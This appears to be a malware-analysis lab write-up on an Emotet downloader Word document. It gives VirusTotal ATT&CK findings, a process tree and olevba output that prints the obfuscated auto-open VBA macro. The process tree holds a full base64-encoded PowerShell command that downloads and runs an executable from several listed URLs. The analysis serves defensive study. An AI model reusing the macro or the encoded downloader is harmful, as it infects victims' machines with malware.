# Maldoc 101

 - https://www.virustotal.com/gui/file/d50d98dcc8b7043cb5c38c3de36a2ad62b293704e3cf23b0cd7450174df53fee
     - 48 / 66
     - Popular threat label: downloader.emotet/w97m
     - Creation Time: 2020-07-22 23:12:00 UTC
     - First Submission: 2020-07-22 23:21:02 UTC 
     - Mitre Attack Tactics and Techniques
         - Execution TA0002
             - Windows Management Instrumentation T1047
                 - Creates processes via WMI
                 - Queries process information (via WMI, Win32_Process)
             - Command and Scripting Interpreter T1059
                 - Very long command line found
                 - Very long cmdline option found, this is very uncommon (may be encrypted or packed)
                 - Decoded suspicious Command
                 - Adversaries may abuse command and script interpreters to execute commands, scripts, or binaries.
             - PowerShell T1059.001
                 - Malicious encrypted Powershell command line found
                 - PowerShell case anomaly found
                 - Encrypted powershell cmdline option found
             - Visual Basic T1059.005
                 - Detected 3 macros into the Office file
                 - Detected an Office file containing a macro with auto execution
                 - Detected an Office file containing a macro with suspicious content.
             - Scripting T1064
                 - Executes macro automatically on target "document" and event "open".
                 - Document contains embedded VBA macros
                 - Document contains an embedded VBA macro which executes code when the document is opened / closed
                 - Document contains macro has some blacklisted funcionts like Shell, Execute, Excel4Macro, CreateProcess etc..
                 - *This technique has been deprecated.*
             - Shared Modules T1129
                 - The process attempted to dynamically load a malicious function
             - Exploitation for Client Execution T1203
                 - Document exploit detected (process start blacklist hit)
                 - Potential document exploit detected (performs DNS queries)
                 - Potential document exploit detected (performs HTTP gets)
                 - Potential document exploit detected (unknown TCP traffic)
         - Persistence TA0003
             - Office Application Startup T1137
                 - Detected 3 macros into the Office file
             - Hijack Execution Flow T1574
             - DLL Side-Loading T1574.002
                 - Tries to load missing DLLs
         - Privilege Escalation TA0004
             - Process Injection T1055
                 - Spawns processes
             - Hijack Execution Flow T1574
             - DLL Side-Loading T1574.002
                 - Tries to load missing DLLs
         - Defense Evasion TA0005
             - Obfuscated Files or Information T1027
                (Process #3) wmiprvse.exe executes base64-encoded Powershell command.
             - Masquerading T1036
                 - Creates files inside the user directory
                 - Creates files inside the system directory
                 - The Office document presents VBA stomping indicators.
             - Process Injection T1055
                 - Spawns processes
             - Scripting T1064
                 - Executes macro automatically on target "document" and event "open".
                 - Document contains embedded VBA macros
                 - Document contains an embedded VBA macro which executes code when the document is opened / closed
                 - Document contains macro has some blacklisted funcionts like Shell, Execute, Excel4Macro, CreateProcess etc..
                 - *This technique has been deprecated.*
             - Deobfuscate/Decode Files or Information T1140
                (Process #3) wmiprvse.exe executes base64-encoded Powershell command.
                 - Encrypted powershell cmdline option found
                 - Decoded suspicious Command
             - Indirect Command Execution T1202
                 - Detected an Office file containing a macro with auto execution
                 - Detected an Office file containing a macro with suspicious content.
                 - Decoded suspicious Command
             - Virtualization/Sandbox Evasion T1497
                 - May sleep (evasive loops) to hinder dynamic analysis
                 - Contains long sleeps (>= 3 min)
                 - Contains medium sleeps (>= 30s)
                 - Queries disk information (often used to detect virtual machines)
             - Impair Defenses T1562
                 - Disable or Modify Tools T1562.001
                     - Office document tries to convince victim to disable security protection (e.g. to enable ActiveX or Macros)
                     - Adds / modifies Windows certificates
             - Hijack Execution Flow T1574
                 - DLL Side-Loading T1574.002
                     - Tries to load missing DLLs
         - Discovery TA0007
             - Application Window Discovery T1010
                 - Sample monitors Window changes (e.g. starting applications), analyze the sample with the simulation cookbook
             - Query Registry T1012
                 - Adversaries may interact with the Windows Registry to gather information about the system, configuration, and installed software.
             - Remote System Discovery T1018
                 - Reads the hosts file
             - Process Discovery T1057
                 - Queries a list of all running processes
                 - The process has tried to detect the debugger probing the use of page guards.
                 - The process attempted to detect a running debugger using common APIs
             - System Information Discovery T1082
                 - Reads software policies
                 - Queries the volume information (name, serial number etc) of a device
                 - Queries process information (via WMI, Win32_Process)
                 - Checks if Microsoft Office is installed
                 - Queries disk information (often used to detect virtual machines)
                 - An adversary may attempt to get detailed information about the operating system and hardware, including version, patches, hotfixes, service packs, and architecture.
             - File and Directory Discovery T1083
                 - Reads ini files
             - Virtualization/Sandbox Evasion T1497
                 - May sleep (evasive loops) to hinder dynamic analysis
                 - Contains long sleeps (>= 3 min)
                 - Contains medium sleeps (>= 30s)
                 - Queries disk information (often used to detect virtual machines)
             - Software Discovery T1518
                 - Security Software Discovery T1518.001
                     - May try to detect the virtual machine to hinder analysis (VM artifact strings found in memory)
                     - Queries disk information (often used to detect virtual machines)
         - Command and Control TA0011
             - Application Layer Protocol T1071
                (Process #5) powershell.exe connects to https://holfve.se/images/1ckw5mj49w_2k11px_d/.
                 - Downloads files from webservers via HTTP
                 - Performs DNS lookups
                 - Uses HTTPS
                 - Tries to download or post to a non-existing http route (HTTP/1.1 404 Not Found / 503 Service Unavailable)
                 - Tries to download or post to a non-existing HTTP route (HTTP/1.1 404 Not Found / 503 Service Unavailable)
                 - Adversaries may communicate using application layer protocols to avoid detection/network filtering by blending  in with existing traffic.
             - Non-Application Layer Protocol T1095
                 - Downloads files from webservers via HTTP
                 - Performs DNS lookups
                 - Tries to download or post to a non-existing http route (HTTP/1.1 404 Not Found / 503 Service Unavailable)
                 - Tries to download or post to a non-existing HTTP route (HTTP/1.1 404 Not Found / 503 Service Unavailable)
             - Ingress Tool Transfer T1105
                 - Downloads files from webservers via HTTP
                 - Tries to download or post to a non-existing http route (HTTP/1.1 404 Not Found / 503 Service Unavailable)
                 - Some HTTP requests failed (404). It is likely the sample will exhibit less behavior
                 - Tries to download or post to a non-existing HTTP route (HTTP/1.1 404 Not Found / 503 Service Unavailable)
                 - Some HTTP requests failed (404). It is likely that the sample will exhibit less behavior.
             - Encrypted Channel T1573
                 - Uses HTTPS
                 - Uses HTTPS for network communication, use the SSL MITM Proxy cookbook for further analysis
         - Defense Evasion TA0030
             - Obfuscated Files or Information T1406
                 - Document contains VBA stomped code (only p-code) potentially bypassing AV detection
    - Processes Tree
         - 2184 - %windir%\System32\svchost.exe -k WerSvcGroup
         - 2796 - wmiadap.exe /F /T /R
         - 2840 - %windir%\system32\wbem\wmiprvse.exe
         - 2552 - "%ProgramFiles(x86)%\Microsoft Office\Office14\WINWORD.EXE" %SAMPLEPATH%
         - 2000 - "C:\Program Files (x86)\Microsoft Office\Office14\WINWORD.EXE" "C:\Users\<USER>\AppData\Local\Temp\images.bin.doc" /q
         - 2492 - %ProgramFiles%\microsoft office\office14\winword.exe
         - 848 - \<SYSTEM32\>\svchost.exe
         - 3024 - \<SYSTEM32\>\wbem\wmiprvse.exe
         - 2756 - \<SYSTEM32\>\windowspowershell\v1.0\powershell.exe
         - 940 - \<SYSTEM32\>\svchost.exe
            - 2756 - \<SYSTEM32\>\windowspowershell\v1.0\powershell.exe
         - 2596 - \<SYSTEM32\>\conhost.exe
         - 1192 - %CommonProgramFiles%\microsoft shared\officesoftwareprotectionplatform\osppsvc.exe
         - 2600 - \<SYSTEM32\>\wbem\wmiprvse.exe
         - 2964 - C:\Program Files (x86)\Microsoft Office\Office14\WINWORD.EXE
         - 2748 - C:\Windows\System32\WindowsPowerShell\v1.0\powersheLL.exe
         - 2264 - C:\Users\Lucas\337.exe
         - 412 - C:\Windows\SysWOW64\Utilman\PATHPING.exe
         - proc_1 - winword.exe
             - proc_2 - svchost.exe
                 - proc_3 - wmiprvse.exe
                     - proc_5 - powershell.exe
                     - proc_13 - 337.exe
                         - proc_14 - napmontr.exe
         - 2864 - WINWORD.EXE
         - 596 - svchost.exe
         - 2580 - WINWORD.EXE
         - 456 - "C:\Program Files\Microsoft Office\Office16\MsoSync.exe"
         - 2304 - WINWORD.EXE
         - 2168 - c68b941c97862e457d2c721b6f5b2e5d.exe
         - 5756 - "C:\Program Files\Microsoft Office\Office16\WINWORD.EXE" /Automation -Embedding
         - 4964 - C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe powersheLL -e JABsAGkAZQBjAGgAcgBvAHUAaAB3AHUAdwA9ACcAdgB1AGEAYwBkAG8AdQB2AGMAaQBvAHgAaABhAG8AbAAnADsAWwBOAGUAdAAuAFMAZQByAHYAaQBjAGUAUABvAGkAbgB0AE0AYQBuAGEAZwBlAHIAXQA6ADoAIgBTAEUAYABjAHUAUgBpAFQAeQBgAFAAUgBPAGAAVABvAEMAYABvAGwAIgAgAD0AIAAnAHQAbABzADEAMgAsACAAdABsAHMAMQAxACwAIAB0AGwAcwAnADsAJABkAGUAaQBjAGgAYgBlAHUAZAByAGUAaQByACAAPQAgACcAMwAzADcAJwA7ACQAcQB1AG8AYQBkAGcAbwBpAGoAdgBlAHUAbQA9ACcAZAB1AHUAdgBtAG8AZQB6AGgAYQBpAHQAZwBvAGgAJwA7ACQAdABvAGUAaABmAGUAdABoAHgAbwBoAGIAYQBlAHkAPQAkAGUAbgB2ADoAdQBzAGUAcgBwAHIAbwBmAGkAbABlACsAJwBcACcAKwAkAGQAZQBpAGMAaABiAGUAdQBkAHIAZQBpAHIAKwAnAC4AZQB4AGUAJwA7ACQAcwBpAGUAbgB0AGUAZQBkAD0AJwBxAHUAYQBpAG4AcQB1AGEAYwBoAGwAbwBhAHoAJwA7ACQAcgBlAHUAcwB0AGgAbwBhAHMAPQAuACgAJwBuACcAKwAnAGUAdwAtAG8AYgAnACsAJwBqAGUAYwB0ACcAKQAgAG4ARQB0AC4AdwBlAEIAYwBsAEkAZQBuAFQAOwAkAGoAYQBjAGwAZQBlAHcAeQBpAHEAdQA9ACcAaAB0AHQAcABzADoALwAvAGgAYQBvAHEAdQBuAGsAbwBuAGcALgBjAG8AbQAvAGIAbgAvAHMAOQB3ADQAdABnAGMAagBsAF8AZgA2ADYANgA5AHUAZwB1AF8AdwA0AGIAagAvACoAaAB0AHQAcABzADoALwAvAHcAdwB3AC4AdABlAGMAaAB0AHIAYQB2AGUAbAAuAGUAdgBlAG4AdABzAC8AaQBuAGYAbwByAG0AYQB0AGkAbwBuAGwALwA4AGwAcwBqAGgAcgBsADYAbgBuAGsAdwBnAHkAegBzAHUAZAB6AGEAbQBfAGgAMwB3AG4AZwBfAGEANgB2ADUALwAqAGgAdAB0AHAAOgAvAC8AZABpAGcAaQB3AGUAYgBtAGEAcgBrAGUAdABpAG4AZwAuAGMAbwBtAC8AdwBwAC0AYQBkAG0AaQBuAC8ANwAyAHQAMABqAGoAaABtAHYANwB0AGEAawB3AHYAaQBzAGYAbgB6AF8AZQBlAGoAdgBmAF8AaAA2AHYAMgBpAHgALwAqAGgAdAB0AHAAOgAvAC8AaABvAGwAZgB2AGUALgBzAGUALwBpAG0AYQBnAGUAcwAvADEAYwBrAHcANQBtAGoANAA5AHcAXwAyAGsAMQAxAHAAeABfAGQALwAqAGgAdAB0AHAAOgAvAC8AdwB3AHcALgBjAGYAbQAuAG4AbAAvAF8AYgBhAGMAawB1AHAALwB5AGYAaAByAG0AaAA2AHUAMABoAGUAaQBkAG4AdwByAHUAdwBoAGEAMgB0ADQAbQBqAHoANgBwAF8AeQB4AGgAeQB1ADMAOQAwAGkANgBfAHEAOQAzAGgAawBoADMAZABkAG0ALwAnAC4AIgBzAGAAUABsAGkAVAAiACgAWwBjAGgAYQByAF0ANAAyACkAOwAkAHMAZQBjAGMAaQBlAHIAZABlAGUAdABoAD0AJwBkAHUAdQB6AHkAZQBhAHcAcAB1AGEAcQB1ACcAOwBmAG8AcgBlAGEAYwBoACgAJABnAGUAZQByAHMAaQBlAGIAIABpAG4AIAAkAGoAYQBjAGwAZQBlAHcAeQBpAHEAdQApAHsAdAByAHkAewAkAHIAZQB1AHMAdABoAG8AYQBzAC4AIgBkAE8AVwBOAGAAbABvAEEAYABkAGYAaQBgAEwAZQAiACgAJABnAGUAZQByAHMAaQBlAGIALAAgACQAdABvAGUAaABmAGUAdABoAHgAbwBoAGIAYQBlAHkAKQA7ACQAYgB1AGgAeABlAHUAaAA9ACcAZABvAGUAeQBkAGUAaQBkAHEAdQBhAGkAagBsAGUAdQBjACcAOwBJAGYAIAAoACgALgAoACcARwBlAHQALQAnACsAJwBJAHQAZQAnACsAJwBtACcAKQAgACQAdABvAGUAaABmAGUAdABoAHgAbwBoAGIAYQBlAHkAKQAuACIAbABgAGUATgBHAFQASAAiACAALQBnAGUAIAAyADQANwA1ADEAKQAgAHsAKABbAHcAbQBpAGMAbABhAHMAcwBdACcAdwBpAG4AMwAyAF8AUAByAG8AYwBlAHMAcwAnACkALgAiAEMAYABSAGUAYQBUAGUAIgAoACQAdABvAGUAaABmAGUAdABoAHgAbwBoAGIAYQBlAHkAKQA7ACQAcQB1AG8AbwBkAHQAZQBlAGgAPQAnAGoAaQBhAGYAcgB1AHUAegBsAGEAbwBsAHQAaABvAGkAYwAnADsAYgByAGUAYQBrADsAJABjAGgAaQBnAGMAaABpAGUAbgB0AGUAaQBxAHUAPQAnAHkAbwBvAHcAdgBlAGkAaABuAGkAZQBqACcAfQB9AGMAYQB0AGMAaAB7AH0AfQAkAHQAbwBpAHoAbAB1AHUAbABmAGkAZQByAD0AJwBmAG8AcQB1AGwAZQB2AGMAYQBvAGoAJwA=
         - 5568 - C:\Windows\System32\conhost.exe C:\Windows\system32\conhost.exe 0xffffffff -ForceV1 

```
┌──(kali㉿kali)-[~/Downloads/MalDoc101]
└─$ EntropyAnalysis sample.bin                                                                               

EntropyAnalysis  Copyright (C) 2023, 2024  Maurice Lambert
This program comes with ABSOLUTELY NO WARRANTY.
This is free software, and you are welcome to redistribute it
under certain conditions.

'sample.bin' full file entropy analysis:
000000000000-00000002b42b    6.558692148709907
                                                                                                                                                                                                                                           
┌──(kali㉿kali)-[~/Downloads/MalDoc101]
└─$ sha256sum sample.bin      
d50d98dcc8b7043cb5c38c3de36a2ad62b293704e3cf23b0cd7450174df53fee  sample.bin
                                                                                                                                                                                                                                           
┌──(kali㉿kali)-[~/Downloads/MalDoc101]
└─$ msoffcrypto-tool -t -v sample.bin                                                               
Version: 5.0.1
sample.bin: not encrypted
                                                                                                                                                                                                                                           
┌──(kali㉿kali)-[~/Downloads/MalDoc101]
└─$ olevba --deobf sample.bin                                  
olevba 0.60.1 on Python 3.11.9 - http://decalage.info/python/oletools
===============================================================================
FILE: sample.bin
Type: OLE
-------------------------------------------------------------------------------
VBA MACRO diakzouxchouz.cls 
in file: sample.bin - OLE stream: 'Macros/VBA/diakzouxchouz'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
Private Sub _
Document_open()
boaxvoebxiotqueb
End Sub

-------------------------------------------------------------------------------
VBA MACRO roubhaol.frm 
in file: sample.bin - OLE stream: 'Macros/VBA/roubhaol'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
(empty macro)
-------------------------------------------------------------------------------
VBA MACRO govwiahtoozfaid.bas 
in file: sample.bin - OLE stream: 'Macros/VBA/govwiahtoozfaid'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
Function boaxvoebxiotqueb()
gooykadheoj = Chr(roubhaol.Zoom + Int(5 * 3))
Dim c7ÓATOQe2Ëj As Integer
c7ÓATOQe2Ëj = 6
Do While c7ÓATOQe2Ëj < 6 + 2
c7ÓATOQe2Ëj = c7ÓATOQe2Ëj + 5: DoEvents
Loop
haothkoebtheil = "2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fqw2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fqin2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fqm2342772g3&*gs7712ffvs626fqgm2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fqt2342772g3&*gs7712ffvs626fq" + gooykadheoj + "2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fq:w2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fqin2342772g3&*gs7712ffvs626fq322342772g3&*gs7712ffvs626fq_2342772g3&*gs7712ffvs626fq" + roubhaol.joefwoefcheaw + "2342772g3&*gs7712ffvs626fqr2342772g3&*gs7712ffvs626fqo2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fqc2342772g3&*gs7712ffvs626fqes2342772g3&*gs7712ffvs626fqs2342772g3&*gs7712ffvs626fq"
Dim t0Á7ÖVhC As String
t0Á7ÖVhC = Replace$("NrsGblssw", "NrsGbl", "jeSyf")
deulsaocthuul = juuvzouchmiopxeox(haothkoebtheil)
Dim aboKTWBmOV As Variant
Set tiajriokchaoy = CreateObject(deulsaocthuul)
Dim Li2ÚJ8âfUTJJ As Boolean
deaknaugthein = roubhaol.kaizseah.ControlTipText
Dim Wmuaj As String
Wmuaj = Replace$("LqdFaWZRoPXoybkSqY", "LqdFaWZRoP", "nIEI6Ý")
giakfeiw = deulsaocthuul + gooykadheoj + roubhaol.paerwagyouqumeid.ControlTipText + deaknaugthein
Dim lgiLh7Ë As Object
queegthaen = giakfeiw + roubhaol.joefwoefcheaw
Dim FZV4ÇKPQ As Integer
FZV4ÇKPQ = 4
Do While FZV4ÇKPQ < 4 + 5
FZV4ÇKPQ = FZV4ÇKPQ + 3: DoEvents
Loop
Set deavjoajsear = luumlaud(queegthaen)
Dim kRpYwyW As String
kRpYwyW = Replace$("f4åL5åJqZNvlk", "f4åL5åJ", "TFRkfTygd")
xve = Array _
("1234444123", tiajriokchaoy. _
Create(geulgelquuuj, kaenhaig, deavjoajsear), "9938723")
Dim C0ÄjVh As Integer
C0ÄjVh = 9
Do While C0ÄjVh < 9 + 1
C0ÄjVh = C0ÄjVh + 1: DoEvents
Loop
End Function
Function juuvzouchmiopxeox(yiajthoavheiw)
geutyoeytiestheug = yiajthoavheiw
Dim QSuRcu As Currency
feaxgeip = Split(geutyoeytiestheug, "2342772g3&*gs7712ffvs626fq")
Dim J1Â8ÀXwEwAd As String
J1Â8ÀXwEwAd = Replace$("UBZIWrn7ÆJAPVmt", "UBZI", "hsvq")
jaquhoiqu = csqw + Join(feaxgeip, eihnx)
Dim gBv As Object
juuvzouchmiopxeox = jaquhoiqu
Dim lqsqsHrCH As Boolean
End Function
Function geulgelquuuj()
sjiqw = roubhaol.gaoddaicsauktheb.Pages(10 / 10).ControlTipText
Dim ISXQDR As Integer
ISXQDR = 2
Do While ISXQDR < 2 + 7
ISXQDR = ISXQDR + 9: DoEvents
Loop
geulgelquuuj = juuvzouchmiopxeox(sjiqw)
Dim kbqvO4Ä7Çr As Byte
End Function
Function luumlaud(zeolkaepxoag)
Set luumlaud = CreateObject(zeolkaepxoag)
Dim vPu As String
vPu = Replace$("BenqV1áigVwifwdQq", "BenqV1ái", "on5Â")
luumlaud _
. _
showwindow = (mujgoiy + jioyseertioch) + (neivberziok + xuajroegquoudcaij)
Dim osWIUnikOk As String
osWIUnikOk = Replace$("cLwhWVLMDSQFh3ÔT7É", "cLwhWVLMDS", "AvYXNNS")
End Function

-------------------------------------------------------------------------------
VBA MACRO VBA_P-code.txt 
in file: VBA P-code - OLE stream: 'VBA P-code'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
' Processing file: sample.bin
' ===============================================================================
' Module streams:
' Macros/VBA/diakzouxchouz - 1367 bytes
' Line #0:
'       LineCont 0x0004 02 00 00 00
'       FuncDefn (Sub diakzouxchouz())
' Line #1:
'       ArgsCall Document_open 0x0000 
' Line #2:
'       EndSub 
' Line #3:
' Macros/VBA/roubhaol - 1187 bytes
' Macros/VBA/govwiahtoozfaid - 5705 bytes
' Line #0:
'       FuncDefn (Function Document_open())
' Line #1:
'       Ld roubhaol 
'       MemLd Chr 
'       LitDI2 0x0005 
'       LitDI2 0x0003 
'       Mul 
'       FnInt 
'       Add 
'       ArgsLd gooykadheoj 0x0001 
'       St govwiahtoozfaid 
' Line #2:
'       Dim 
'       VarDefn Zoom (As Integer)
' Line #3:
'       LitDI2 0x0006 
'       St Zoom 
' Line #4:
'       Ld Zoom 
'       LitDI2 0x0006 
'       LitDI2 0x0002 
'       Add 
'       Lt 
'       DoWhile 
' Line #5:
'       Ld Zoom 
'       LitDI2 0x0005 
'       Add 
'       St Zoom 
'       BoS 0x0000 
'       ArgsCall DoEvents 0x0000 
' Line #6:
'       Loop 
' Line #7:
'       LitStr 0x010B "2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fqw2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fqin2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fqm2342772g3&*gs7712ffvs626fqgm2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fqt2342772g3&*gs7712ffvs626fq"
'       Ld govwiahtoozfaid 
'       Add 
'       LitStr 0x00BD "2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fq:w2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fqin2342772g3&*gs7712ffvs626fq322342772g3&*gs7712ffvs626fq_2342772g3&*gs7712ffvs626fq"
'       Add 
'       Ld roubhaol 
'       MemLd haothkoebtheil 
'       Add 
'       LitStr 0x00BC "2342772g3&*gs7712ffvs626fqr2342772g3&*gs7712ffvs626fqo2342772g3&*gs7712ffvs626fq2342772g3&*gs7712ffvs626fqc2342772g3&*gs7712ffvs626fqes2342772g3&*gs7712ffvs626fqs2342772g3&*gs7712ffvs626fq"
'       Add 
'       St c7ÓATOQe2Ëj 
' Line #8:
'       Dim 
'       VarDefn joefwoefcheaw (As String)
' Line #9:
'       LitStr 0x0009 "NrsGblssw"
'       LitStr 0x0006 "NrsGbl"
'       LitStr 0x0005 "jeSyf"
'       ArgsLd t0Á7ÖVhC$ 0x0003 
'       St joefwoefcheaw 
' Line #10:
'       Ld c7ÓATOQe2Ëj 
'       ArgsLd deulsaocthuul 0x0001 
'       St Replace 
' Line #11:
'       Dim 
'       VarDefn juuvzouchmiopxeox (As Variant)
' Line #12:
'       SetStmt 
'       Ld Replace 
'       ArgsLd tiajriokchaoy 0x0001 
'       Set aboKTWBmOV 
' Line #13:
'       Dim 
'       VarDefn CreateObject (As Boolean)
' Line #14:
'       Ld roubhaol 
'       MemLd deaknaugthein 
'       MemLd ControlTipText 
'       St Li2ÚJ8âfUTJJ 
' Line #15:
'       Dim 
'       VarDefn kaizseah (As String)
' Line #16:
'       LitStr 0x0012 "LqdFaWZRoPXoybkSqY"
'       LitStr 0x000A "LqdFaWZRoP"
'       LitStr 0x0006 "nIEI6Ý"
'       ArgsLd t0Á7ÖVhC$ 0x0003 
'       St kaizseah 
' Line #17:
'       Ld Replace 
'       Ld govwiahtoozfaid 
'       Add 
'       Ld roubhaol 
'       MemLd giakfeiw 
'       MemLd ControlTipText 
'       Add 
'       Ld Li2ÚJ8âfUTJJ 
'       Add 
'       St Wmuaj 
' Line #18:
'       Dim 
'       VarDefn paerwagyouqumeid (As Object)
' Line #19:
'       Ld Wmuaj 
'       Ld roubhaol 
'       MemLd haothkoebtheil 
'       Add 
'       St lgiLh7Ë 
' Line #20:
'       Dim 
'       VarDefn queegthaen (As Integer)
' Line #21:
'       LitDI2 0x0004 
'       St queegthaen 
' Line #22:
'       Ld queegthaen 
'       LitDI2 0x0004 
'       LitDI2 0x0005 
'       Add 
'       Lt 
'       DoWhile 
' Line #23:
'       Ld queegthaen 
'       LitDI2 0x0003 
'       Add 
'       St queegthaen 
'       BoS 0x0000 
'       ArgsCall DoEvents 0x0000 
' Line #24:
'       Loop 
' Line #25:
'       SetStmt 
'       Ld lgiLh7Ë 
'       ArgsLd deavjoajsear 0x0001 
'       Set FZV4ÇKPQ 
' Line #26:
'       Dim 
'       VarDefn luumlaud (As String)
' Line #27:
'       LitStr 0x000D "f4åL5åJqZNvlk"
'       LitStr 0x0007 "f4åL5åJ"
'       LitStr 0x0009 "TFRkfTygd"
'       ArgsLd t0Á7ÖVhC$ 0x0003 
'       St luumlaud 
' Line #28:
'       LineCont 0x0008 03 00 00 00 08 00 00 00
'       LitStr 0x000A "1234444123"
'       Ld Create 
'       Ld geulgelquuuj 
'       Ld FZV4ÇKPQ 
'       Ld aboKTWBmOV 
'       ArgsMemLd xve 0x0003 
'       LitStr 0x0007 "9938723"
'       ArgsArray Array 0x0003 
'       St kRpYwyW 
' Line #29:
'       Dim 
'       VarDefn kaenhaig (As Integer)
' Line #30:
'       LitDI2 0x0009 
'       St kaenhaig 
' Line #31:
'       Ld kaenhaig 
'       LitDI2 0x0009 
'       LitDI2 0x0001 
'       Add 
'       Lt 
'       DoWhile 
' Line #32:
'       Ld kaenhaig 
'       LitDI2 0x0001 
'       Add 
'       St kaenhaig 
'       BoS 0x0000 
'       ArgsCall DoEvents 0x0000 
' Line #33:
'       Loop 
' Line #34:
'       EndFunc 
' Line #35:
'       FuncDefn (Function deulsaocthuul(C0ÄjVh))
' Line #36:
'       Ld C0ÄjVh 
'       St yiajthoavheiw 
' Line #37:
'       Dim 
'       VarDefn geutyoeytiestheug (As Currency)
' Line #38:
'       Ld yiajthoavheiw 
'       LitStr 0x001A "2342772g3&*gs7712ffvs626fq"
'       ArgsLd feaxgeip 0x0002 
'       St QSuRcu 
' Line #39:
'       Dim 
'       VarDefn Split (As String)
' Line #40:
'       LitStr 0x000F "UBZIWrn7ÆJAPVmt"
'       LitStr 0x0004 "UBZI"
'       LitStr 0x0004 "hsvq"
'       ArgsLd t0Á7ÖVhC$ 0x0003 
'       St Split 
' Line #41:
'       Ld jaquhoiqu 
'       Ld QSuRcu 
'       Ld Join 
'       ArgsLd csqw 0x0002 
'       Add 
'       St J1Â8ÀXwEwAd 
' Line #42:
'       Dim 
'       VarDefn eihnx (As Object)
' Line #43:
'       Ld J1Â8ÀXwEwAd 
'       St deulsaocthuul 
' Line #44:
'       Dim 
'       VarDefn gBv (As Boolean)
' Line #45:
'       EndFunc 
' Line #46:
'       FuncDefn (Function Create())
' Line #47:
'       LitDI2 0x000A 
'       LitDI2 0x000A 
'       Div 
'       Ld roubhaol 
'       MemLd gaoddaicsauktheb 
'       ArgsMemLd Pages 0x0001 
'       MemLd ControlTipText 
'       St lqsqsHrCH 
' Line #48:
'       Dim 
'       VarDefn sjiqw (As Integer)
' Line #49:
'       LitDI2 0x0002 
'       St sjiqw 
' Line #50:
'       Ld sjiqw 
'       LitDI2 0x0002 
'       LitDI2 0x0007 
'       Add 
'       Lt 
'       DoWhile 
' Line #51:
'       Ld sjiqw 
'       LitDI2 0x0009 
'       Add 
'       St sjiqw 
'       BoS 0x0000 
'       ArgsCall DoEvents 0x0000 
' Line #52:
'       Loop 
' Line #53:
'       Ld lqsqsHrCH 
'       ArgsLd deulsaocthuul 0x0001 
'       St Create 
' Line #54:
'       Dim 
'       VarDefn ISXQDR (As Byte)
' Line #55:
'       EndFunc 
' Line #56:
'       FuncDefn (Function deavjoajsear(kbqvO4Ä7Çr))
' Line #57:
'       SetStmt 
'       Ld kbqvO4Ä7Çr 
'       ArgsLd tiajriokchaoy 0x0001 
'       Set deavjoajsear 
' Line #58:
'       Dim 
'       VarDefn zeolkaepxoag (As String)
' Line #59:
'       LitStr 0x0011 "BenqV1áigVwifwdQq"
'       LitStr 0x0008 "BenqV1ái"
'       LitStr 0x0004 "on5Â"
'       ArgsLd t0Á7ÖVhC$ 0x0003 
'       St zeolkaepxoag 
' Line #60:
'       LineCont 0x0008 01 00 00 00 02 00 00 00
'       Ld showwindow 
'       Ld mujgoiy 
'       Add 
'       Paren 
'       Ld jioyseertioch 
'       Ld neivberziok 
'       Add 
'       Paren 
'       Add 
'       Ld deavjoajsear 
'       MemSt vPu 
' Line #61:
'       Dim 
'       VarDefn xuajroegquoudcaij (As String)
' Line #62:
'       LitStr 0x0012 "cLwhWVLMDSQFh3ÔT7É"
'       LitStr 0x000A "cLwhWVLMDS"
'       LitStr 0x0007 "AvYXNNS"
'       ArgsLd t0Á7ÖVhC$ 0x0003 
'       St xuajroegquoudcaij 
' Line #63:
'       EndFunc 
' Line #64:
-------------------------------------------------------------------------------
VBA FORM STRING IN 'sample.bin' - OLE stream: 'Macros/roubhaol/o'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
joopxof
-------------------------------------------------------------------------------
VBA FORM STRING IN 'sample.bin' - OLE stream: 'Macros/roubhaol/o'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
caorfauxleir
-------------------------------------------------------------------------------
VBA FORM STRING IN 'sample.bin' - OLE stream: 'Macros/roubhaol/o'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
foewdaibzian
-------------------------------------------------------------------------------
VBA FORM STRING IN 'sample.bin' - OLE stream: 'Macros/roubhaol/o'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
yoewcheuypouc
-------------------------------------------------------------------------------
VBA FORM STRING IN 'sample.bin' - OLE stream: 'Macros/roubhaol/o'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
duuhfeupniwboha
-------------------------------------------------------------------------------
VBA FORM STRING IN 'sample.bin' - OLE stream: 'Macros/roubhaol/i09/o'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
�Page1O3G
-------------------------------------------------------------------------------
VBA FORM STRING IN 'sample.bin' - OLE stream: 'Macros/roubhaol/i09/o'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
�Page2O3G
-------------------------------------------------------------------------------
VBA FORM STRING IN 'sample.bin' - OLE stream: 'Macros/roubhaol/i09/o'
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - 
